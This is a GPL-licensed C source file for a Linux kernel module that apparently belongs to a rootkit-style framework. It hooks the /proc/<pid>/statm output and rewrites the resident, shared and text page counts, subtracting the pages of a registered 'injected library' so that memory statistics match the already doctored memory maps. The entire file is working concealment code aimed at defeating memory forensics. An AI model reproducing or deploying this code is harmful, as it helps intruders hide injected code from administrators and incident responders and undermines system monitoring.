// SPDX-License-Identifier: GPL-2.0
/*
 * /proc/<pid>/statm is a single_open() surface.  The fields are:
 *   size resident shared text lib data dt
 * The injected library contributes pages to resident/shared/text; subtract
 * the registered VMA page count so the totals match the visible maps.
 */

#include <linux/kernel.h>
#include <linux/seq_file.h>
#include <linux/mm.h>
#include <linux/string.h>
#include "singularity_core.h"

static unsigned long sg_hidden_pages(pid_t tgid)
{
	struct sg_entry *e;
	unsigned long irq_flags;
	unsigned long pages = 0;

	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		if (e->pid != tgid || !(e->flags & HK_FLAG_STATM) || !e->size)
			continue;
		pages += (e->size + PAGE_SIZE - 1) >> PAGE_SHIFT;
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);
	return pages;
}

static void sg_statm_subtract(struct seq_file *m, unsigned long pages)
{
	char *buf = m->buf;
	size_t len = m->count;
	size_t i = 0;
	int field = 0;

	while (i < len && field <= 6) {
		size_t start;

		while (i < len && buf[i] == ' ')
			i++;
		start = i;
		while (i < len && buf[i] != ' ' && buf[i] != '\n')
			i++;
		if (start == i)
			break;

		if (field >= 1 && field <= 3) {
			char tmp[32], repl[32];
			size_t tlen = min(i - start, sizeof(tmp) - 1);
			unsigned long value;
			int rlen;

			memcpy(tmp, buf + start, tlen);
			tmp[tlen] = '\0';
			if (kstrtoul(tmp, 10, &value) == 0 && value >= pages) {
				rlen = snprintf(repl, sizeof(repl), "%lu",
						value - pages);
				if (rlen > 0 && (size_t)rlen <= tlen) {
					memcpy(buf + start, repl, rlen);
					if ((size_t)rlen < tlen)
						memset(buf + start + rlen, ' ',
						       tlen - rlen);
				}
			}
		}
		field++;
	}
}

static void sg_statm_filter(struct seq_file *m)
{
	unsigned long pages;

	pages = sg_hidden_pages(sg_single_pid(m));
	if (!pages)
		return;

	sg_statm_subtract(m, pages);
	sg_forensic_log(current->pid, "proc_statm", "adjusted_statm", 0);
}

int l6_statm_install(void)
{
	return sg_proc_single_register_flags(SG_SINGLE_STATM, HK_FLAG_STATM,
					     "statm", sg_statm_filter);
}

void l6_statm_uninstall(void)
{
	sg_proc_single_unregister(SG_SINGLE_STATM, sg_statm_filter);
}
